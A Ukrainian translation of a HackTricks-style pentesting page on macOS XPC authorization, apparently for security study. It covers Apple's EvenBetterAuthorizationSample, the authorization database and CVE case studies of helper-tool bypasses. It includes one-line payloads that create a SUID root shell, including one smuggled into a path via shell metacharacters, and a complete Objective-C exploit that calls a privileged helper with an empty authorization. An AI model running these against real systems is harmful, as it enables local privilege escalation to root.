# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>Авторизація XPC у macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>Авторизація XPC

Apple також пропонує інший спосіб перевірити, чи має процес, що встановлює з’єднання, **дозвіл на виклик відкритого методу XPC**.<sup>[[2]](#references)</sup>

Коли застосунку потрібно **виконувати дії з правами привілейованого користувача**, замість запуску застосунку з такими правами зазвичай встановлюють HelperTool від імені root як службу XPC, яку застосунок може викликати для виконання цих дій. Однак застосунок, що викликає службу, має бути достатньо авторизованим.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection завжди повертає YES

Приклад можна знайти в [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). У `App/AppDelegate.m` застосунок намагається **підключитися** до **HelperTool**. А у `HelperTool/HelperTool.m` функція **`shouldAcceptNewConnection`** **не перевіряє** жодної з раніше зазначених вимог. Вона завжди повертає YES:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Докладніше про належне налаштування цієї перевірки:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Права застосунку

Однак **під час виклику методу HelperTool виконується певна авторизація**.

Функція **`applicationDidFinishLaunching`** з `App/AppDelegate.m` створює порожнє посилання на авторизацію після запуску застосунку. Це має завжди вдаватися.\
Потім вона намагається **додати кілька прав** до цього посилання на авторизацію, викликаючи `setupAuthorizationRights`:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

Функція `setupAuthorizationRights` з `Common/Common.m` зберігає в базі даних авторизації `/var/db/auth.db` права застосунку. Зверніть увагу, що вона додає лише ті права, яких ще немає в базі даних:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Функція `enumerateRightsUsingBlock` використовується для отримання дозволів застосунку, визначених у `commandInfo`:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Це означає, що після завершення цього процесу дозволи, оголошені в `commandInfo`, буде збережено в `/var/db/auth.db`. Для **кожного методу** , який **потребує автентифікації**, у базі даних містяться **назва права** та **`kCommandKeyAuthRightDefault`**. Останнє **визначає, хто може отримати це право**.<sup>[[1]](#references)</sup>

Існують різні рівні доступу, що визначають, хто може мати право. Деякі з них визначені у [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) (їх [повний перелік наведено тут](https://www.dssw.co.uk/reference/authorization-rights/)), але коротко:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Назва</th><th width="165">Значення</th><th>Опис</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Будь-хто</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Ніхто</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Поточний користувач має бути адміністратором (у групі адміністраторів)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Попросіть користувача автентифікуватися.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Попросіть користувача автентифікуватися. Він має бути адміністратором (у групі адміністраторів)</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Укажіть правила</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Укажіть додаткові примітки праворуч</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Перевірка прав

У `HelperTool/HelperTool.m` функція **`readLicenseKeyAuthorization`** перевіряє, чи має викликач дозвіл **виконати цей метод** , викликаючи функцію **`checkAuthorization`**. Ця функція перевіряє, чи має **authData** , надісланий процесом-викликачем, **правильний формат** , а потім з’ясовує, **що потрібно для отримання права** викликати певний метод. Якщо все пройшло успішно, **повернене значення `error` буде `nil`**:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Щоб **перевірити вимоги для отримання відповідного права** на виклик цього методу, `authorizationRightForCommand` перевіряє згаданий раніше об’єкт **`commandInfo`** . Потім викликає **`AuthorizationCopyRights`** , щоб перевірити, **чи має викликач права** на виклик функції (зверніть увагу, що прапорці дозволяють взаємодію з користувачем).<sup>[[1]](#references)[[3]](#references)</sup>

У цьому випадку для виклику функції `readLicenseKeyAuthorization` для `kCommandKeyAuthRightDefault` задано значення `@kAuthorizationRuleClassAllow`. Отже, **викликати її може будь-хто**.

### <span class="translation-source-anchor" id="db-information"></span>Інформація про БД

Згадувалося, що ця інформація зберігається в `/var/db/auth.db`. Переглянути всі збережені правила можна за допомогою команди:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Потім можна дізнатися, хто має доступ до цього права, за допомогою команди:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Права з послабленими обмеженнями

**Усі конфігурації дозволів** можна знайти [**тут**](https://www.dssw.co.uk/reference/authorization-rights/), але комбінації, що не потребують взаємодії з користувачем, такі:<sup>[[10]](#references)</sup>

1. **'автентифікувати-користувача': 'false'**
   - Це найпрямолінійніший ключ. Якщо встановити значення `false`, користувачеві не потрібно буде проходити автентифікацію, щоб отримати це право.
   - Використовується **у поєднанні з одним із двох наведених нижче ключів або для зазначення групи** , до якої має належати користувач.
2. **'дозволити-root': 'так'**
   - Якщо користувач працює від імені root (тобто має розширені права), а для цього ключа встановлено значення `true`, він потенційно може отримати це право без додаткової автентифікації. Однак зазвичай для отримання статусу root уже потрібна автентифікація, тож для більшості користувачів це не означає повну відсутність автентифікації.
3. **'власник-сеансу': 'true'**
   - Якщо встановити значення `true`, власник сеансу (користувач, який зараз увійшов у систему) автоматично отримає це право. Це може усунути потребу в додатковій автентифікації, якщо користувач уже ввійшов у систему.
4. **'спільний': 'істина'**
   - Цей ключ не надає права без автентифікації. Натомість, якщо встановити значення `true`, це означає, що після автентифікації право можна спільно використовувати в кількох процесах без повторної автентифікації для кожного з них. Однак для первинного надання права все одно потрібна автентифікація, якщо не поєднати цей ключ з іншими, наприклад `'authenticate-user': 'false'`.

Щоб отримати перелік цікавих прав, можна [**скористатися цим скриптом**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9):

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Розбір випадків обходу авторизації

- **CVE-2025-65842 — Acustica Audio Aquarius HelperTool**: привілейована служба Mach `com.acustica.HelperTool` приймає всі з’єднання, а її процедура `checkAuthorization:` викликає `AuthorizationCopyRights(NULL, …)`, тож проходить будь-який 32-байтовий блок. Потім `executeCommand:authorization:withReply:` передає контрольовані зловмисником рядки, розділені комами, до `NSTask` від імені root, що дає змогу використовувати такі корисні навантаження, як:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

тривіально створити оболонку SUID root. Подробиці — у [цьому дописі](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – InstallationHelper від Plugin Alliance**: слухач завжди повертає YES, і та сама схема з NULL у `AuthorizationCopyRights` з’являється в `checkAuthorization:`. Метод `exchangeAppWithReply:` двічі конкатенує введені зловмисником дані в рядок для `system()`, тож ін’єкція метасимволів оболонки в `appPath` (наприклад, `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) дає змогу виконувати код від root через Mach-сервіс `com.plugin-alliance.pa-installationhelper`. Докладніше [тут](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – допоміжний компонент Jamf Compliance Editor**: під час аудиту створюється `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`, стає доступним Mach-сервіс `com.jamf.complianceeditor.helper`, і експортується `-executeScriptAt:arguments:then:` без перевірки `AuthorizationExternalForm` викликувача чи його підпису коду. Простий експлойт створює порожнє посилання за допомогою `AuthorizationCreate`, підключається через `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]` і викликає метод, щоб виконувати довільні бінарні файли від root. Повні нотатки з реверс-інжинірингу (разом із PoC) — у [дописі Миколи Грималюка](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – допоміжний компонент FortiClient для Mac**: у FortiClient Mac версій 7.0.0–7.0.14, 7.2.0–7.2.8 і 7.4.0–7.4.2 оброблялися спеціально сформовані повідомлення XPC, які доходили до привілейованого допоміжного компонента без механізмів авторизації. Оскільки допоміжний компонент довіряв власному привілейованому `AuthorizationRef`, будь-який локальний користувач, здатний надсилати повідомлення сервісу, міг змусити його виконувати довільні зміни конфігурації або команди від root. Подробиці — у [короткому викладі рекомендацій SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Поради для швидкого первинного аналізу

- Якщо застосунок постачається і з графічним інтерфейсом, і з допоміжним компонентом, порівняйте їхні вимоги до коду та перевірте, чи обмежує `shouldAcceptNewConnection` доступ до слухача за допомогою `-setCodeSigningRequirement:` (або чи перевіряє `SecCodeCopySigningInformation`). Відсутність таких перевірок зазвичай призводить до сценаріїв CWE-863, як у випадку Jamf. Ось як це швидко перевірити:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Порівняйте, що допоміжний компонент *вважає* авторизованим, із тим, що передає клієнт. Під час реверс-інжинірингу встановіть точку зупину на `AuthorizationCopyRights` і переконайтеся, що `AuthorizationRef` походить від `AuthorizationCreateFromExternalForm` (переданого клієнтом), а не з власного привілейованого контексту допоміжного компонента; інакше ви, ймовірно, знайшли шаблон CWE-863, подібний до описаних вище випадків.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Реверс-інжиніринг авторизації

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Перевірка використання EvenBetterAuthorization

Якщо ви знайшли функцію **`[HelperTool checkAuthorization:command:]`** , то, ймовірно, процес використовує згадану раніше схему авторизації:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Якщо ця функція викликає такі API, як `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` і `AuthorizationFree`, вона використовує схему [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154).

Перевірте **`/var/db/auth.db`** , чи можна отримати дозволи на виклик певної привілейованої дії без взаємодії з користувачем.

### <span class="translation-source-anchor" id="protocol-communication"></span>Обмін даними за протоколом

Далі потрібно знайти схему протоколу, щоб налагодити зв’язок із сервісом XPC.

Функція **`shouldAcceptNewConnection`** вказує на протокол, який експортується:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

У цьому випадку маємо те саме, що й у EvenBetterAuthorizationSample: [**перевірте цей рядок**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

Знаючи назву використовуваного протоколу, можна **отримати дамп його оголошення заголовка** за допомогою:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Нарешті, нам потрібно лише знати **назву відкритої служби Mach** , щоб встановити з нею зв’язок. Це можна з’ясувати кількома способами:

- У **`[HelperTool init]`** , де можна побачити використовувану службу Mach:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- У файлі plist для launchd:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Приклад експлуатації

У цьому прикладі створюються:

- Оголошення протоколу з функціями
- Порожній об’єкт авторизації для запиту доступу
- Підключення до служби XPC
- Виклик функції, якщо підключення було успішним

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Інші допоміжні засоби XPC для підвищення привілеїв, які використовувалися

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Apple Developer — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([дзеркало на GitHub](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple Developer — служби авторизації](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Розробник Apple — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: підвищення привілеїв у Jamf Compliance Editor](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: вразливість підвищення привілеїв у FortiClient для Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – локальне підвищення привілеїв через службу XPC Acustica Audio HelperTool в Aquarius Desktop на macOS](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – локальне підвищення привілеїв через службу XPC InstallationHelper від Plugin Alliance](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: підвищення привілеїв у фреймворку Apple EndpointSecurity (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Відкритий код Apple — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Довідник із прав авторизації (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
